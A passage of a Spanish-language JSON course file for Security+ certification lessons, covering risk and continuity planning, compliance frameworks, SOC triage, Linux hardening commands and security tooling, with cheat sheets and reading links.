      "Esta lección convierte esas abstracciones en instintos de trabajo: qué objetivo golpea un ataque de ransomware, por qué una esclusa vence a un cartel cortés y cómo se compensan realmente las tasas de error biométrico."
    ]
  },
  "cy-risk": {
    "cheatSheet": [
      [
        "Cualitativo frente a cuantitativo",
        "Calificaciones frente a cifras en dólares (ALE)"
      ],
      [
        "Matriz de riesgos",
        "Probabilidad × impacto"
      ],
      [
        "Inherente frente a residual",
        "Antes de los controles frente a después"
      ],
      [
        "Apetito frente a tolerancia",
        "Cuánto se acepta frente a variación permitida"
      ],
      [
        "Propietario del riesgo",
        "El negocio, no seguridad"
      ],
      [
        "ALE $50k × 0,5 ARO",
        "$25k justifican controles más baratos"
      ],
      [
        "Resultados del BIA",
        "Funciones críticas, RTO/RPO, dependencias"
      ],
      [
        "MTD",
        "El RTO debe caber dentro"
      ],
      [
        "BCP frente a DRP",
        "Del negocio frente a de TI; DRP ⊂ BCP"
      ],
      [
        "Caliente / tibio / frío",
        "Listo / horas / espacio vacío"
      ],
      [
        "Incremental frente a diferencial",
        "Desde la última copia frente a desde la última completa"
      ],
      [
        "Escalera de pruebas",
        "De mesa → funcional → interrupción completa"
      ]
    ],
    "examples": [
      {
        "code": "ID del riesgo: R-014\nEscenario:     Un ransomware cifra los servidores de archivos vía phishing\nProbabilidad:  Probable (4/5)\nImpacto:       Mayor (4/5)           -> Riesgo inherente 16 (Alto)\nControles:     EDR, copias fuera de línea, formación anti-phishing\nResidual:      Posible (3) x Moderado (3) = 9 (Medio)\nTratamiento:   Mitigar; responsable CIO; revisión trimestral",
        "explanation": "El registro consigna el riesgo inherente, los controles y el riesgo residual, con un responsable. La dirección decide luego si el residual está dentro del apetito.",
        "title": "Entrada cualitativa en el registro de riesgos"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-30 Rev. 1: guía para realizar evaluaciones de riesgos",
        "url": "https://csrc.nist.gov/pubs/sp/800/30/r1/final"
      },
      {
        "title": "NIST SP 800-37 Rev. 2: marco de gestión de riesgos",
        "url": "https://csrc.nist.gov/pubs/sp/800/37/r2/final"
      },
      {
        "title": "Instituto FAIR — análisis factorial del riesgo de información",
        "url": "https://www.fairinstitute.org/"
      }
    ],
    "learn": [
      {
        "body": [
          "Las evaluaciones cualitativas califican los riesgos alto, medio o bajo: rápido y barato. Las cuantitativas les ponen números: la expectativa de pérdida única por la tasa anualizada de ocurrencia da la expectativa de pérdida anualizada en dólares. Usa lo cualitativo para velocidad, lo cuantitativo cuando necesites justificar un presupuesto.",
          "Una matriz de riesgos traza la probabilidad contra el impacto, de modo que la esquina roja —probabilidad alta por impacto alto— exige acción primero. El riesgo inherente es el que enfrentas antes de los controles; el riesgo residual es lo que queda después. El objetivo nunca es riesgo cero; es un riesgo residual igual o inferior al apetito que fijó la dirección.",
          "Existen cuatro respuestas para cualquier riesgo: mitigarlo con controles, transferirlo con seguros o subcontratación, aceptarlo con aprobación formal o evitarlo deteniendo la actividad. La aceptación es una decisión documentada con fecha de caducidad, no negligencia, y la transferencia nunca elimina tu responsabilidad residual."
        ],
        "heading": "Medir y responder al riesgo"
      },
      {
        "body": [
          "El análisis de impacto en el negocio identifica las funciones críticas, fija para cada una los objetivos de tiempo y punto de recuperación, y mapea las dependencias que necesitan. Sus resultados —no la intuición de nadie— impulsan el presupuesto de continuidad. El tiempo máximo de inactividad tolerable lo corona todo: el RTO debe caber dentro del MTD o la recuperación es teatro.",
          "El plan de continuidad del negocio mantiene en marcha a toda la organización y pertenece a la dirección del negocio; el plan de recuperación ante desastres restaura los sistemas de TI y pertenece a TI. El DRP es un subconjunto del BCP. La planificación de sucesión nombra suplentes capacitados para cada rol crítico, porque los incidentes no esperan a que vuelva el único experto.",
          "Ajusta los sitios alternos al RTO: los sitios calientes funcionan listos para una recuperación de segundos a minutos, los tibios necesitan horas, los fríos son espacio vacío para reconstrucciones de días. Separa geográficamente los sitios principal y de recuperación —un desastre regional no debe llevarse ambos— y considera las redes eléctricas y las llanuras de inundación, no solo el kilometraje."
        ],
        "heading": "Análisis de impacto en el negocio y continuidad"
      },
      {
        "body": [
          "Las copias completas copian todo; la incremental copia los cambios desde la última copia de cualquier tipo (rápida a diario, lenta de restaurar); la diferencial copia los cambios desde la última completa (el camino intermedio). Alinea la frecuencia de copias con el objetivo de punto de recuperación: una cinta semanal no puede servir un RPO de cuatro horas.",
          "Prueba el realismo por etapas: los ejercicios de mesa hablan de un escenario, los ejercicios funcionales realmente conmutan los sistemas, las pruebas de interrupción completa ejecutan el negocio desde el sitio alterno. Escala gradualmente, porque las pruebas más realistas arriesgan una interrupción real. Prueba los generadores bajo carga cada mes: un generador sin probar es una esperanza, no un control.",
          "La continuidad vive o muere por la comunicación: quién contacta a quién, por qué canales fuera de banda, con mensajes redactados de antemano para el personal, los clientes, los reguladores y los medios. Ensaya los árboles de llamadas: la gente cambia de número, y un simulacro encuentra las ramas muertas antes que las 2 a. m."
        ],
        "heading": "Copias de seguridad, pruebas y comunicación"
      }
    ],
    "overview": [
      "La seguridad existe para gestionar el riesgo, no para eliminarlo, y el riesgo es un lenguaje de negocios, no técnico. Los líderes deciden cuánto riesgo aceptar; tu trabajo es medirlo honestamente, ponerle precio en dólares o calificaciones claras y bajarlo hasta la línea que trazaron.",
      "Esta lección cubre cómo se evalúan y responden los riesgos, qué produce un análisis de impacto en el negocio y cómo la planificación de continuidad mantiene viva a la organización cuando los controles fallan."
    ]
  },
  "cy-governance": {
    "cheatSheet": [
      [
        "HIPAA",
        "PHI; aviso de brecha en 60 días"
      ],
      [
        "SOX 404",
        "TI controlada para información financiera"
      ],
      [
        "CCPA/CPRA",
        "Saber, eliminar, optar por no vender"
      ],
      [
        "PCI DSS",
        "12 familias; el volumen fija SAQ frente a ROC"
      ],
      [
        "Derechos RGPD",
        "Acceso, rectificación, supresión, portabilidad, oposición"
      ],
      [
        "RMF del NIST",
        "Preparar→Categorizar→Seleccionar→Implementar→Evaluar→Autorizar→Supervisar"
      ],
      [
        "27001 frente a 27002",
        "SGSI certificable frente a código de práctica"
      ],
      [
        "CIS IG1/2/3",
        "Higiene básica → madura"
      ],
      [
        "Criterios SOC 2",
        "Seguridad + D, IP, C, P"
      ],
      [
        "Gobernar CSF 2.0",
        "Contexto, estrategia de riesgo, cadena de suministro"
      ],
      [
        "Contraseñas 800-63B",
        "Largas, sin rotación forzada, comprobación de listas filtradas"
      ],
      [
        "Auditoría interna frente a externa",
        "Dirección/continua frente a reguladores/puntual"
      ],
      [
        "Minimización / limitación de finalidad",
        "Solo lo que necesitas / solo para lo recogido"
      ],
      [
        "Responsable frente a encargado",
        "Decide el porqué frente a actúa según instrucciones"
      ],
      [
        "Riesgo de cuarta parte",
        "Los proveedores de tus proveedores"
      ],
      [
        "Requisitos de un SLA",
        "Niveles, medición, remedios"
      ]
    ],
    "examples": [
      {
        "code": "Política      «Todo acceso remoto debe usar MFA.»              (obligatorio, alto nivel)\nEstándar      «MFA debe ser FIDO2 o app autenticadora.»        (obligatorio, específico)\nProcedimiento «1. Abrir el portal  2. Registrar la clave  3. Probar ...»  (pasos obligatorios)\nDirectriz     «Guarda una clave de respaldo en un lugar seguro.»  (recomendado)",
        "explanation": "Las políticas enuncian la intención y las aprueba la dirección; los estándares y procedimientos las hacen medibles; las directrices son consejos.",
        "title": "Política, estándar, procedimiento, directriz"
      }
    ],
    "further_reading": [
      {
        "title": "Texto completo del RGPD",
        "url": "https://gdpr-info.eu/"
      },
      {
        "title": "NIST SP 800-53 Rev. 5: controles de seguridad y privacidad",
        "url": "https://csrc.nist.gov/pubs/sp/800/53/r5/upd1/final"
      },
      {
        "title": "Estándares PCI DSS",
        "url": "https://www.pcisecuritystandards.org/standards/pci-dss/"
      }
    ],
    "learn": [
      {
        "body": [
          "HIPAA protege la información de salud en manos de entidades cubiertas y sus socios comerciales, con notificación de brecha en 60 días. Sarbanes-Oxley exige información financiera confiable, lo que fuerza sistemas de TI controlados bajo la Sección 404. La Regla de Salvaguardas de la GLBA exige programas de seguridad escritos en instituciones financieras, definidas con amplitud suficiente para incluir concesionarios de autos que ofrecen financiación.",
          "La CCPA/CPRA de California otorga a los consumidores derechos a saber, eliminar y optar por no participar en la venta o el intercambio de datos personales. FERPA protege los registros educativos de los estudiantes. FISMA hace que los sistemas federales se categoricen, controlen, evalúen, autoricen y supervisen continuamente mediante el Marco de Gestión de Riesgos del NIST.",
          "PCI DSS es un estándar de la industria, no una ley, pero sus doce familias de requisitos atan a cualquiera que maneje datos de tarjetas, y el volumen de transacciones decide si te autoevalúas o enfrentas un Informe de Cumplimiento en sitio. El RGPD añade derechos de los interesados —acceso, rectificación, supresión, portabilidad, oposición— y la Directiva ePrivacy superpone el consentimiento de cookies."
        ],
        "heading": "El panorama del cumplimiento"
      },
      {
        "body": [
          "El Marco de Gestión de Riesgos del NIST se ejecuta en siete pasos, siendo la autorización una decisión de riesgo explícita.",
          {
            "stack": {
              "items": [
                {
                  "badge": "1",
                  "does": "Fijar el contexto, los roles y la estrategia de riesgo antes de cualquier trabajo en el sistema.",
                  "name": "Preparar"
                },
                {
                  "badge": "2",
                  "does": "Calificar el sistema por el impacto de perder confidencialidad, integridad o disponibilidad.",
                  "name": "Categorizar"
                },
                {
                  "badge": "3",
                  "does": "Elegir una línea base de controles y adaptarla.",
                  "name": "Seleccionar"
                },
                {
                  "badge": "4",
                  "does": "Poner los controles en su sitio y documentarlos.",
                  "name": "Implementar"
                },
                {
                  "badge": "5",
                  "does": "Probar que los controles funcionan como se pretendía.",
                  "name": "Evaluar"
                },
                {
                  "badge": "6",
                  "does": "Un alto funcionario acepta explícitamente el riesgo residual.",
                  "name": "Autorizar"
                },
                {
                  "badge": "7",
                  "does": "Vigilar los controles y el riesgo continuamente, y reevaluar ante cambios.",
                  "name": "Supervisar"
                }
              ],
              "title": "Marco de Gestión de Riesgos del NIST (SP 800-37)"
            }
          },
          "ISO 27001 enuncia requisitos certificables para un sistema de gestión de seguridad de la información; ISO 27002 es el código de práctica complementario, e ISO 27701 extiende ambos a la privacidad.",
          "Los Controles CIS v8 organizan dieciocho controles en Grupos de Implementación: IG1 es la higiene cibernética básica que toda organización debería alcanzar, IG2 e IG3 añaden profundidad para las maduras. SOC 2 informa sobre cinco criterios de servicios de confianza —Seguridad más Disponibilidad, Integridad del Procesamiento, Confidencialidad y Privacidad según se necesite— bajo el estándar de auditoría SSAE 18.",
          "El CSF 2.0 del NIST añadió Gobernar como sexta función de alto nivel, colocando el contexto organizacional, la estrategia de riesgo y la supervisión de la cadena de suministro sobre las cinco originales.",
          {
            "stack": {
              "items": [
                {
                  "badge": "GV",
                  "does": "Contexto organizacional, estrategia de riesgo, política y supervisión de la cadena de suministro; se sitúa sobre las otras cinco.",
                  "name": "Gobernar",
                  "tag": "Nuevo en 2.0"
                },
                {
                  "badge": "ID",
                  "does": "Entender los activos, los riesgos y el contexto del negocio.",
                  "name": "Identificar"
                },
                {
                  "badge": "PR",
                  "does": "Salvaguardas que limitan o contienen un incidente.",
                  "name": "Proteger"
                },
                {
                  "badge": "DE",
                  "does": "Encontrar rápidamente eventos de ciberseguridad.",
                  "name": "Detectar"
                },
                {
                  "badge": "RS",
                  "does": "Actuar ante un incidente detectado.",
                  "name": "Responder"
                },
                {
                  "badge": "RC",
                  "does": "Restaurar capacidades y servicios.",
                  "name": "Recuperar"
                }
              ],
              "title": "Funciones del CSF 2.0 del NIST"
            }
          },
          "Para la nube, la Matriz de Controles en la Nube de la CSA mapea los controles de proveedores a ISO, SOC 2 y otros, y FedRAMP estandariza la autorización para el uso federal estadounidense de la nube."
        ],
        "heading": "Marcos que organizan la seguridad"
      },
      {
        "body": [
          "Recoge y conserva solo lo que necesitas —la minimización de datos reduce tanto el radio de impacto de una brecha como la carga de cumplimiento— y úsalo solo para el fin recogido, que es la limitación de finalidad. Conoce tus regímenes de datos: la PII identifica a una persona, la PHI es datos de salud, la PCI es datos de titulares de tarjetas, cada uno desencadena leyes y manejos distintos.",
          "La soberanía de datos significa que los datos responden a las leyes donde residen, impulsando las decisiones de residencia y región en la nube. El derecho de supresión es fácil de prometer y difícil de entregar: cada copia debe encontrarse entre copias de seguridad, registros, analíticas y sistemas de proveedores. La verdadera anonimización escapa del alcance del RGPD; la mera desidentificación, donde la reidentificación sigue siendo posible, no.",
          "Incorpora la privacidad desde el principio en vez de añadirla después. El responsable decide los fines y medios y carga con la responsabilidad principal; el encargado actúa solo según instrucciones. Mover datos personales a través de fronteras necesita una decisión de adecuación, Cláusulas Contractuales Tipo o Normas Corporativas Vinculantes, y el tratamiento de alto riesgo desencadena primero una Evaluación de Impacto en la Protección de Datos."
        ],
        "heading": "Principios de privacidad y derechos sobre los datos"
      },
      {
        "body": [
          "Las políticas fijan la intención: el uso aceptable define el comportamiento permitido y las consecuencias; la retención de datos fija cuánto vive cada tipo y cómo muere; el BYOD descansa en la inscripción MDM más la contenedorización; y la política de IR autoriza, el plan organiza, el playbook ejecuta. NIST 800-63B modernizó el pensamiento sobre contraseñas: frases de paso largas, sin rotación forzada sin causa y comprobaciones contra listas filtradas.",
          "Las auditorías internas sirven a la dirección y pueden ejecutarse continuamente; las externas sirven a reguladores o clientes y son puntuales. Un buen alcance enuncia objetivos, sistemas, período y criterios antes del trabajo de campo. Los hallazgos significan que un control falló y exigen respuestas con fecha; la auditoría continua reemplaza el muestreo anual con pruebas automatizadas siempre activas.",
          "Examina a los proveedores antes de firmar —postura de seguridad, salud financiera, evidencia de cumplimiento, historial de incidentes— porque la palanca se evapora tras firmar el contrato. Exige cláusulas de derecho de auditoría, define SLA con medición y remedios (no deseos), y recuerda el riesgo de cuarta parte: los proveedores de tus proveedores, a quienes nunca examinaste. Da de baja por completo: las cuentas VPN huérfanas de proveedores son una vía clásica de brecha."
        ],
        "heading": "Políticas, auditorías y riesgo de terceros"
      }
    ],
    "overview": [
      "Alguien tiene que decidir qué significa «suficientemente seguro», probarlo ante terceros y mantener honestos a los proveedores. Eso es la gobernanza: las leyes que te constriñen, los marcos que te organizan, las auditorías que te verifican y los contratos que atan a tus terceros.",
      "Esta lección mapea el panorama de cumplimiento que Security+ examina —HIPAA, SOX, PCI DSS, RGPD y compañía— además de los marcos, los principios de privacidad y las prácticas de riesgo de proveedores que convierten la política en prueba."
    ]
  },
  "secplus-soc-scenarios": {
    "cheatSheet": [
      [
        "Orden de clasificación",
        "Contener → investigar → recuperar"
      ],
      [
        "Viaje imposible",
        "Dos lugares a la vez = compromiso hasta demostrar lo contrario"
      ],
      [
        "Bombardeo push",
        "Muchas solicitudes y luego una aprobación; mata la sesión"
      ],
      [
        "Correlación",
        "Señales débiles se componen en indicadores fuertes"
      ],
      [
        "Ajuste de alertas",
        "Estrechar el alcance, medir, nunca solo eliminar"
      ],
      [
        "Caída silenciosa de EPS",
        "Hueco de ingestión: una caída de detección"
      ],
      [
        "Niveles de retención",
        "Caliente 90 d / tibio meses / frío archivo de cumplimiento"
      ],
      [
        "Método de caza",
        "Hipótesis + línea base + investigación de atípicos"
      ],
      [
        "Graduación SOAR",
        "Solo alerta → humano en el bucle → autónomo"
      ],
      [
        "Buen relevo",
        "Cronología, IoC, preguntas abiertas, próximos pasos"
      ],
      [
        "MTTD / MTTR",
        "Medir hasta la recuperación completa, no la contención"
      ],
      [
        "NTP",
        "La sincronización de reloj es un control de seguridad para la correlación"
      ]
    ],
    "examples": [
      {
        "code": "Escenario: los usuarios informan ventanas emergentes; el EDR muestra muchos hosts\n           contactando un dominio nuevo cada 5 minutos.\n\nPaso 1  ¿Qué está pasando?   Balizado -> C2 probable\nPaso 2  ¿Qué se pregunta?    «MEJOR primera acción»\nPaso 3  Eliminar:            reinstalar todo (demasiado pronto), ignorar (mal)\nPaso 4  Respuesta:           bloquear el dominio y aislar los hosts afectados",
        "explanation": "Identifica el ataque y luego lee exactamente lo que pregunta la cuestión: primero, mejor o más probable. La contención suele venir antes que la erradicación.",
        "title": "Trabajar una pregunta de escenario"
      }
    ],
    "further_reading": [
      {
        "title": "MITRE ATT&CK",
        "url": "https://attack.mitre.org/"
      },
      {
        "title": "Sigma — formato de firma genérico para sistemas SIEM",
        "url": "https://github.com/SigmaHQ/sigma"
      },
      {
        "title": "SANS Internet Storm Center",
        "url": "https://isc.sans.edu/"
      }
    ],
    "learn": [
      {
        "body": [
          "La clasificación responde una pregunta: ¿es malicioso y sigue activo? Hasta saberlo, la postura defendible es la contención: desactivar la cuenta, aislar el host, revocar las sesiones. La investigación procede luego sin que el atacante observe o se propague. Cada minuto de acceso autenticado del atacante es una posible pérdida de datos.",
          "El viaje imposible es física, no política: una cuenta en dos lugares a la vez está comprometida hasta demostrar lo contrario, y ninguna garantía de un gerente lo anula. El bombardeo de notificaciones push, el movimiento lateral a un controlador de dominio y el balizado comparten la misma señal: comportamiento de máquina que ninguna explicación humana justifica. Verifica después de la contención, nunca antes.",
          "La correlación es la razón de ser de los SIEM: un inicio de sesión fallido desde un país nuevo significa poco solo, pero un fallo seguido de un éxito desde ese país seguido de una descarga grande es un patrón. Entrénate para leer combinaciones, no alertas."
        ],
        "heading": "Clasificación: contener primero, investigar después"
      },
      {
        "body": [
          "La fatiga de alertas es un fallo de proceso con una solución técnica: las reglas ruidosas necesitan precisión, no eliminación. Estrecha el alcance de la regla —exige un inicio de sesión admin, excluye fuentes conocidas buenas, añade correlación— y luego mide durante dos semanas. Cerrar en masa es un problema de cultura que el ajuste solo no arreglará.",
          "La canalización de registros es invisible hasta que se rompe: colectores y reenviadores, análisis, normalización, retención caliente/tibia/fría. Una caída silenciosa de EPS o una fuente sin analizar tras una actualización de firmware es una caída de detección: trátala como tal, arregla el analizador y rellena desde los registros en bruto para que el hueco siga siendo buscable.",
          "Mide resultados, no ruido: tasa de verdaderos positivos, tiempo medio de detección y respuesta hasta la recuperación completa, y causas repetidas. El volumen de alertas mide cuán ruidoso es el SOC; MTTD/MTTR mide cuán bueno es."
        ],
        "heading": "Ajuste, canalizaciones y métricas honestas"
      },
      {
        "body": [
          "La caza de amenazas parte de una hipótesis y una línea base: enumera un mecanismo en toda la flota e investiga los valores atípicos. Contar en pila las tareas programadas o las suscripciones WMI funciona porque la actividad legítima se repite miles de veces: los atacantes se esconden en las desviaciones raras.",
          "Los relevos de turno son donde mueren las investigaciones. Un buen relevo documenta la cronología, los IoC, lo que se bloqueó y, crucialmente, lo que aún no se comprobó —persistencia, movimiento lateral— con próximos pasos explícitos. Los supuestos no dichos se convierten en seguimientos perdidos.",
          "SOAR se gana su sitio en el trabajo de alto volumen y bajo juicio: clasificación de phishing, enriquecimiento, tickets, bloqueo de IoC. Las automatizaciones nuevas se gradúan de solo alerta a humano en el bucle a autónomas según el radio de impacto: un falso positivo en un playbook de aislamiento automático es una caída que causaste tú mismo."
        ],
        "heading": "Caza, relevos y la capa humana"
      }
    ],
    "overview": [
      "Las operaciones de seguridad son la disciplina de convertir señales en decisiones bajo presión. Cada escenario de esta lección es un juicio que un analista enfrenta realmente: una alerta que podría ser nada o todo, una regla ruidosa que todos han aprendido a ignorar, un usuario que jura que «solo estaba navegando». El movimiento correcto rara vez es primero el técnico: es el operacional: contener, verificar, escalar, comunicar.",
      "Esta lección cubre la clasificación y correlación SIEM, el ajuste de alertas, los playbooks SOAR, las canalizaciones de registros y la retención, las hipótesis de caza de amenazas, y los relevos y métricas que mantienen honesto a un SOC. Si los mazos de fundamentos te enseñaron el vocabulario, estos escenarios te enseñan los reflejos."
    ]
  },
  "secplus-hardening-vuln": {
    "cheatSheet": [
      [
        "Priorización",
        "Exposición + explotabilidad + valor del activo, no CVSS solo"
      ],
      [
        "Cambio de emergencia",
        "Para vulnerabilidades de borde explotadas; anillos y reversión igual"
      ],
      [
        "Sistemas sin parche",
        "Segmentar, lista blanca, monitorear, documentar excepción"
      ],
      [
        "Deriva de línea base",
        "Imponer como código; alertar; excepciones rastreadas y temporales"
      ],
      [
        "Imágenes doradas",
        "Reconstruir cada mes en pipeline, escanear antes de promover"
      ],
      [
        "Excepciones",
        "Escritas, firmadas, control compensatorio, vencimiento"
      ],
      [
        "Descubrimiento",
        "Escaneos continuos reconciliados con la CMDB"
      ],
      [
        "Servidores zombi",
        "Aislar → verificar dependencias → borrar → retirar del dominio"
      ],
      [
        "Credenciales por defecto",
        "Priorizar por radio de impacto; runbook para dispositivos nuevos"
      ],
      [
        "SLA de vulnerabilidades",
        "Limitados por riesgo; cada hallazgo tiene dueño"
      ],
      [
        "Métricas al consejo",
        "MTTR en KEV/expuestos, envejecimiento de excepciones, repeticiones"
      ],
      [
        "Buckets públicos",
        "Bloqueo de acceso público por defecto + control CI"
      ]
    ],
    "examples": [
      {
        "code": "apt update && apt upgrade -y                 # parche\nsystemctl disable --now telnet.socket cups   # retirar servicios innecesarios\nsed -i 's/^#*PermitRootLogin.*/PermitRootLogin no/' /etc/ssh/sshd_config\nsed -i 's/^#*PasswordAuthentication.*/PasswordAuthentication no/' /etc/ssh/sshd_config\nufw default deny incoming && ufw allow 22/tcp && ufw enable\nsystemctl restart ssh",
        "explanation": "Parchea, retira lo que no necesitas, exige claves en vez de contraseñas y deniega por defecto en el firewall. Los benchmarks CIS dan una lista completa.",
        "title": "Endurecer un servidor Linux nuevo"
      }
    ],
    "further_reading": [
      {
        "title": "Catálogo CISA de vulnerabilidades explotadas conocidas",
        "url": "https://www.cisa.gov/known-exploited-vulnerabilities-catalog"
      },
      {
        "title": "Benchmarks CIS",
        "url": "https://www.cisecurity.org/cis-benchmarks"
      },
      {
        "title": "NIST SP 800-40 Rev. 4: guía de planificación de gestión de parches",
        "url": "https://csrc.nist.gov/pubs/sp/800/40/r4/final"
      }
    ],
    "learn": [
      {
        "body": [
          "CVSS mide la vulnerabilidad; el riesgo la mide en tu entorno. Un RCE expuesto a Internet con exploit público supera a un crítico en un host aislado sin exploit — exposición más explotabilidad vence al número. Los elementos del catálogo KEV y la cercanía a las joyas de la corona desempatan.",
          "El cambio de emergencia existe justo para esto: una vulnerabilidad de borde explotada públicamente no puede esperar al comité del viernes. Pero las emergencias también exigen disciplina — anillos por etapas, reversión probada, comunicación clara — o el parche se vuelve su propia caída.",
          "Los SLA deben codificar el riesgo para ser reales: críticos expuestos a Internet en días, altos internos en semanas, todo rastreado con dueños y fechas. «Todo es crítico» significa que nada lo es."
        ],
        "heading": "Prioriza por exposición, no solo por severidad"
      },
      {
        "body": [
          "Una línea base segura es una configuración aprobada y bloqueada contra la que se compara cada sistema — benchmarks CIS o STIG como plantilla, impuestos como código. La deriva es la enemiga constante: los cambios «necesarios para diagnosticar» se acumulan hasta que la flota ya no coincide con el estándar. Alerta sobre la deriva y exige excepciones rastreadas y temporales.",
          "Algunos sistemas nunca podrán parchearse: la caja XP que controla la prensa, el termostato del proveedor en quiebra, el ERP en fin de vida. El playbook es siempre el mismo — aislar en un segmento dedicado, permitir solo el tráfico que la función necesita, monitorear el segmento y documentar la excepción de riesgo con fecha de revisión.",
          "Imágenes doradas, guardarraíles CI y ajustes cloud de denegar por defecto hacen del estado seguro el defecto. Las malas configuraciones repetidas — el tercer bucket público, los mismos 40 parches faltantes en cada VM nueva — son fallos de guardarraíles, no de capacitación."
        ],
        "heading": "Líneas base, deriva y los sin parche"
      },
      {
        "body": [
          "Las excepciones de vulnerabilidad son aceptaciones de riesgo limitadas en el tiempo: escritas, firmadas al nivel de autoridad correcto, con controles compensatorios y vencimiento. Cuando el control compensatorio muere o vence la revisión, la excepción muere con ellos. La aceptación verbal se evapora en el primer incidente.",
          "Los activos desconocidos son activos sin parche. El descubrimiento debe ser continuo y reconciliado con la CMDB, porque los escaneos solo ven lo que se les apunta. Los servidores dados de baja aún encendidos y unidos al dominio son infraestructura de atacante en espera — aísla, verifica dependencias, luego borra y retira correctamente.",
          "Responde a «¿estamos más seguros?» con resultados: tiempo medio de remediación de críticos expuestos, envejecimiento de excepciones, hallazgos repetidos. Los conteos de tickets cerrados premian hallazgos fáciles; el consejo debe saber qué tan rápido mueren los peligrosos."
        ],
        "heading": "Excepciones, activos y medición honesta"
      }
    ],
    "overview": [
      "El endurecimiento (hardening) y la gestión de vulnerabilidades son donde la seguridad se encuentra con el calendario: cada parche compite con la disponibilidad, cada línea base con la comodidad, cada excepción con la memoria. Los escenarios de esta lección son las decisiones que un ingeniero de seguridad realmente toma — qué hallazgo obtiene la ventana de emergencia, qué hacer con el sistema que nunca podrá parchearse, cómo responder a «¿estamos más seguros?»",
      "Esta lección cubre la priorización de parches por exposición y explotabilidad, líneas base seguras y deriva, descubrimiento de activos, controles compensatorios para sistemas sin parche, disciplina de excepciones y las métricas que prueban que un programa de vulnerabilidades funciona."
    ]
  },
  "secplus-secops-tooling": {
    "cheatSheet": [
      [
        "Manipulación EDR + registros borrados",
        "Aislar — técnica, no un fallo"
      ],
      [
        "LOLBins",
        "Juzga padre-hijo + ubicación + salida, no el binario"
      ],
      [
        "Bucle de cuarentena NAC",
        "Revisa desajuste de telemetría antes de saltar"
      ],
      [
        "Wi-Fi de invitados",
        "Aislar por completo; el registro es secundario"
      ],
      [
        "Ajuste DLP",
        "Excepciones estrechas con aprobación, nunca apagado general"
      ],
      [
        "JML",
        "El sistema de RR. HH. de registro impulsa aprovisionar/desaprovisionar"
      ],
      [
        "Cuentas huérfanas",
        "Primer vector interno; corrige la fuente, no solo las cuentas"
      ],
      [
        "PAM",
        "Bóveda, rotación, JIT, sesión grabada"
      ],
      [
        "Break-glass",
        "Doble control, registrado, rotación obligatoria después"
      ],
      [
        "Orden SOAR",
        "Solo-alerta → humano en el bucle → autónomo"
      ],
      [
        "Federación",
        "Una identidad, una política MFA, un interruptor de apagado"
      ],
      [
        "Control USB",
        "GPO/MDM aplicada + monitoreo + excepciones aprobadas"
      ]
    ],
    "examples": [
      {
        "code": "Pregunta                                    Herramienta\n------------------------------------------  ---------------------\n¿Qué puertos están abiertos en este host?   nmap -sV 10.0.0.5\n¿Qué cruza el cable?                        tcpdump / Wireshark\n¿Qué CVE conocidos afectan estos hosts?     Escáner de vulnerabilidades\n¿Qué pasó en todos los sistemas a las 02:00? Búsqueda SIEM\n¿Este archivo es malicioso?                 Sandbox / hash",
        "explanation": "Los escenarios de examen suelen describir la pregunta y esperar el nombre de la herramienta. Relaciona la necesidad con la fuente de datos.",
        "title": "¿Qué herramienta responde qué pregunta?"
      }
    ],
    "further_reading": [
      {
        "title": "Documentación de Microsoft Defender for Endpoint",
        "url": "https://learn.microsoft.com/en-us/defender-endpoint/"
      },
      {
        "title": "MITRE ATT&CK — técnicas empresariales",
        "url": "https://attack.mitre.org/techniques/enterprise/"
      },
      {
        "title": "NIST SP 800-83 Rev. 1: guía de prevención y manejo de incidentes de malware",
        "url": "https://csrc.nist.gov/pubs/sp/800/83/r1/final"
      }
    ],
    "learn": [
      {
        "body": [
          "EDR pregunta «¿qué acaba de hacer este proceso?» — relaciones padre-hijo, líneas de comando, salida de red. Rundll32 cargando una DLL desde Descargas con tráfico saliente es técnica living-off-the-land que ninguna explicación de usuario revierte. Cuando el propio agente es manipulado — servicio desactivado, registros borrados — no es un fallo; aísla de inmediato.",
          "EDR es configuración por plataforma, no un control único: las cargas de servidor exigen sus políticas de escaneo de memoria y comportamiento, probadas con emulación de adversario. Y cuando el atacante posee admin local, los registros locales no son el sistema de registro — el reenvío en tiempo real al SIEM preserva la evidencia.",
          "Los huecos de cobertura son hallazgos sobre el control, no sobre el usuario: un DLP que no se disparó en una subida de navegador significa que el alcance o la salud del agente falló. Verifica alcance y salud antes de culpar a nadie."
        ],
        "heading": "EDR: confía en la telemetría, aísla ante la técnica"
      },
      {
        "body": [
          "NAC filtra por identidad más salud: parcheado, conforme, autenticado. El perfilado sin agente por huella da a dispositivos no gestionables — sensores, cámaras, BYOD — un hogar segmentado en vez de confianza ciega. Los bucles de cuarentena suelen ser desajustes de telemetría: valida qué mide realmente la comprobación de salud antes de saltar el control.",
          "Las redes de invitados no son confiables por definición: el control que importa es el aislamiento — VLAN separada, aislamiento de clientes, sin rutas corporativas — no la fuerza del portal cautivo. Un probador pivotando de invitados a la LAN corporativa significa que falló la segmentación, no el registro.",
          "DLP muere el día que bloquea permanentemente el trabajo legítimo. Ajusta los patrones, acota estrechamente las excepciones con aprobación — el flujo de contratos de legal, no todo el departamento — porque un control rodeado no protege nada."
        ],
        "heading": "NAC y DLP: aplica, sin detener el negocio"
      },
      {
        "body": [
          "El ciclo de vida de identidad corre sobre el sistema de RR. HH. de registro: ingreso, movimiento, salida, plantillas por rol y revocación el mismo día. Las hojas manuales son donde nacen las cuentas huérfanas — y las cuentas privilegiadas huérfanas son persistencia de atacante. Las viejas cuentas de servicio se acotan, se reemplazan con identidades gestionadas de privilegio mínimo y se retiran con ventana de reversión.",
          "El acceso privilegiado está en bóveda, justo a tiempo, con sesión grabada, y break-glass solo bajo doble control con rotación obligatoria después. La grabación es la mitad de responsabilidad de la elevación; saltarla «por velocidad» convierte JIT en privilegio permanente con pasos extra.",
          "Automatiza primero trabajo de alto volumen y bajo juicio — triaje de phishing, enriquecimiento, bloqueo de IoC — y gradúa playbooks nuevos de solo-alerta a humano en el bucle a autónomo por radio de impacto. La remediación totalmente automática el primer día convierte el primer falso positivo en la caída que causaste."
        ],
        "heading": "Operaciones de identidad y disciplina de automatización"
      }
    ],
    "overview": [
      "Las herramientas no aseguran nada — las herramientas operadas, sí. EDR que nadie ajusta, NAC que pone en cuarentena las laptops equivocadas, DLP que bloquea a legal hasta exigir su retiro: cada control de esta lección es poderoso y cada uno falla mal configurado, mal acotado o creído ciegamente. Los escenarios tratan de operar la pila, no de comprarla.",
